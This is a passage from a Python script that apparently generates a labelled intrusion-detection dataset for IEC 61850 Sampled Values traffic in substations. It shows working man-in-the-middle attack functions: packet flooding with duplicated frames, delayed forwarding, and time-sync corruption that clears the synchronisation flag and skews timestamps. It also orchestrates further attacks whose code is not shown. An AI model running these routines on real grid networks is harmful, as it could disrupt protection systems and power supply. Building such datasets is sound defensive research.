    """PACKET_FLOODING: forward original then inject N-1 duplicates."""
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue
        io.send(raw)
        logger.log(build_row(sv, "packet_flooding", cfg=cfg))
        burst = random.randint(4, 12)
        for i in range(1, burst + 1):
            cnt = (sv.smp_cnt + i) % SV_WRAP if sv.smp_cnt is not None else i
            dup = bytearray(raw)
            if not patch_smp_cnt(dup, sv, cnt):
                dup = bytearray(build_l2_frame(
                    sv.src_mac, sv.dst_mac, sv.app_id,
                    cnt, sv.samples or _default_samples(cfg),
                    sv.smp_rate or cfg.smp_rate,
                    sv.sv_id or cfg.sv_id, sv.dat_set or cfg.dat_set,
                ))
            io.send(bytes(dup))
            logger.log(build_row(sv, "packet_flooding", cfg=cfg))

def run_delay(io: PacketIO, logger: CsvLogger, cfg,
              mode: str, duration_sec: float):
    """DELAY: hold packets for delay_ms ms then release."""
    delay_us = cfg.delay_ms * 1000
    delay_queue: deque = deque()
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is not None:
            sv = parse_sv_frame(raw)
            if sv and sv.app_id == TARGET_APPID:
                actual_delay = delay_us
                if mode == "random":
                    actual_delay += random.randint(50, 500)
                release_at = time.monotonic() + actual_delay / 1_000_000.0
                delay_queue.append((release_at, raw, sv))

        now = time.monotonic()
        while delay_queue and delay_queue[0][0] <= now:
            _, frame, sv = delay_queue.popleft()
            io.send(frame)
            logger.log(build_row(sv, f"delay/{mode}", cfg=cfg))
        time.sleep(0.0001)

def run_time_sync_attack(io: PacketIO, logger: CsvLogger, cfg,
                          duration_sec: float):
    """TIME_SYNC_ATTACK: corrupt refrTm timestamp + set Clock-Failure bits."""
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue
        samples = sv.samples if sv.samples else _default_samples(cfg)
        frame_ba = bytearray(raw)
        # smpSynch = 0 (not locked to grandmaster)
        if not patch_smp_synch(frame_ba, sv, 0):
            frame_ba = bytearray(build_l2_frame(
                sv.src_mac, sv.dst_mac, sv.app_id,
                sv.smp_cnt or 0, samples,
                sv.smp_rate or cfg.smp_rate,
                sv.sv_id or cfg.sv_id, sv.dat_set or cfg.dat_set,
                sv.conf_rev or 1, smp_synch=0,
            ))
        skew_ms = random.randint(1, 2)
        patch_refr_tm(frame_ba, sv, skew_ms=skew_ms, corrupt_tq=True)
        io.send(bytes(frame_ba))
        logger.log(build_row(sv, "time_sync_attack", samples, cfg=cfg))

# ── Main orchestrator ─────────────────────────────────────────────────────────
class Config:
    def __init__(self, args):
        self.iface          = args.iface
        self.forward_iface  = args.forward_iface
        self.csv            = args.csv
        self.normal_sec     = args.normal_sec
        self.attack_sec     = args.attack_sec
        self.gap_sec        = args.gap_sec
        self.smp_rate       = args.smp_rate
        self.freq_hz        = args.freq_hz
        self.phase_shift_deg = args.phase_shift_deg
        self.harmonic_frac  = args.harmonic_frac
        self.delay_ms       = args.delay_ms
        self.dry_run        = args.dry_run
        self.src_mac        = args.src_mac
        self.dst_mac        = args.dst_mac
        self.sv_id          = args.sv_id
        self.dat_set        = args.dat_set

def main():
    parser = argparse.ArgumentParser(
        description="IEC 61850 SV attack dataset generator — single continuous run")
    parser.add_argument("--iface",           default="eth0",
                        help="Capture interface (default: eth0)")
    parser.add_argument("--forward-iface",   default="eth1",
                        help="Transmit interface (default: eth1)")
    parser.add_argument("--csv",             default="sv_dataset.csv",
                        help="Output CSV path (default: sv_dataset.csv)")
    parser.add_argument("--normal-sec",      type=float, default=1.0,
                        help="Initial normal warmup duration in seconds (default: 1.0)")
    parser.add_argument("--attack-sec",      type=float, default=0.5,
                        help="Duration of each attack mode window (default: 0.5)")
    parser.add_argument("--gap-sec",         type=float, default=0.5,
                        help="Normal gap between attack modes (default: 0.5)")
    parser.add_argument("--smp-rate",        type=int,   default=4000,
                        help="SV sample rate (default: 4000)")
    parser.add_argument("--freq-hz",         type=float, default=50.0,
                        help="Grid frequency for sine synthesis (default: 50.0)")
    parser.add_argument("--phase-shift-deg", type=float, default=30.0,
                        help="Phase shift angle in degrees (default: 30.0)")
    parser.add_argument("--harmonic-frac",   type=float, default=0.3,
                        help="Harmonic amplitude fraction (default: 0.3)")
    parser.add_argument("--delay-ms",        type=int,   default=50,
                        help="Delay attack hold time in ms (default: 50)")
    parser.add_argument("--src-mac",         default="02:00:00:00:00:01",
                        help="Source MAC for synthetic frames")
    parser.add_argument("--dst-mac",         default="01:0c:cd:04:40:01",
                        help="Destination MAC for synthetic frames")
    parser.add_argument("--sv-id",           default="SV004001",
                        help="svID for synthetic frames")
    parser.add_argument("--dat-set",         default="LD1/LLN0.SVDataSet",
                        help="datSet for synthetic frames")
    parser.add_argument("--dry-run",         action="store_true",
                        help="Simulate without real network I/O (for testing)")
    args = parser.parse_args()

    cfg = Config(args)

    # ── Compute total duration ───────────────────────────────────────────────
    n_attacks = len(ATTACK_SCHEDULE)
    total_sec = (cfg.normal_sec
                 + n_attacks * cfg.attack_sec
                 + (n_attacks - 1) * cfg.gap_sec)

    print("=" * 70)
    print("  IEC 61850 SV Attack Dataset Generator")
    print("=" * 70)
    print(f"  Capture iface : {cfg.iface}")
    print(f"  Forward iface : {cfg.forward_iface}")
    print(f"  CSV output    : {cfg.csv}")
    print(f"  Normal warmup : {cfg.normal_sec} s")
    print(f"  Attack window : {cfg.attack_sec} s × {n_attacks} attacks = "
          f"{n_attacks * cfg.attack_sec:.1f} s")
    print(f"  Normal gap    : {cfg.gap_sec} s × {n_attacks - 1} gaps = "
          f"{(n_attacks - 1) * cfg.gap_sec:.1f} s")
    print(f"  Total runtime : {total_sec:.1f} s  (~{total_sec / 60:.1f} min)")
    print(f"  Dry-run mode  : {cfg.dry_run}")
    print(f"  Attack modes  : {n_attacks}")
    print("=" * 70)
    for i, (scen, mode) in enumerate(ATTACK_SCHEDULE):
        label = f"{scen}/{mode}" if mode else scen
        print(f"  [{i+1:02d}] {label}")
    print("=" * 70)

    # ── Signal handler for graceful exit ────────────────────────────────────
    _stop = threading.Event()
    def _sighandler(sig, frame):
        print("\n[!] Interrupted — flushing CSV and exiting …")
        _stop.set()
    signal.signal(signal.SIGINT,  _sighandler)
    signal.signal(signal.SIGTERM, _sighandler)

    # ── Start packet I/O and CSV logger ─────────────────────────────────────
    io     = PacketIO(cfg)
    logger = CsvLogger(cfg.csv)
    io.start()

    session_start = time.monotonic()

    def elapsed() -> float:
        return time.monotonic() - session_start

    def run_for(fn, *fn_args, duration=cfg.attack_sec):
        """Run fn with io, logger, cfg, *fn_args, duration."""
        fn(io, logger, cfg, *fn_args, duration_sec=duration)

    try:
        # ── Phase 0: initial normal warmup ───────────────────────────────────
        print(f"\n[t={elapsed():6.2f}s]  NORMAL warmup ({cfg.normal_sec} s) …")
        run_for(run_normal, duration=cfg.normal_sec)

        # ── Phase 1: sequential attack modes ─────────────────────────────────
        for i, (scenario, mode) in enumerate(ATTACK_SCHEDULE):
            if _stop.is_set():
                break
            label = f"{scenario}/{mode}" if mode else scenario
            print(f"[t={elapsed():6.2f}s]  [{i+1:02d}/{n_attacks}]  ATTACK  {label}  "
                  f"({cfg.attack_sec} s)")

            if scenario == "data_manipulation":
                run_for(run_data_manipulation, mode)
            elif scenario == "replay":
                run_for(run_replay, mode)
            elif scenario == "sequence_manipulation":
                run_for(run_sequence_manipulation, mode)
            elif scenario == "denial_of_service":
                run_for(run_denial_of_service, mode)
            elif scenario == "false_injection":
                run_for(run_false_injection)
            elif scenario == "man_in_the_middle":
                run_for(run_man_in_the_middle, mode)
            elif scenario == "packet_flooding":
                run_for(run_packet_flooding)
            elif scenario == "delay":
                run_for(run_delay, mode)
            elif scenario == "time_sync_attack":
                run_for(run_time_sync_attack)

            if _stop.is_set():
                break

            # ── gap (normal traffic) between attacks ──────────────────────
            if i < n_attacks - 1 and cfg.gap_sec > 0:
                print(f"[t={elapsed():6.2f}s]           gap   (normal {cfg.gap_sec} s)")
                run_for(run_normal, duration=cfg.gap_sec)

    except Exception as e:
        print(f"\n[error] {e}", file=sys.stderr)
        import traceback; traceback.print_exc()

    finally:
        io.stop()
        logger.stop()
        total_t = elapsed()
        print(f"\n[done]  elapsed={total_t:.1f} s  "
              f"logged={logger.logged}  dropped={logger.dropped}  "
              f"csv={cfg.csv}")

if __name__ == "__main__":
    main()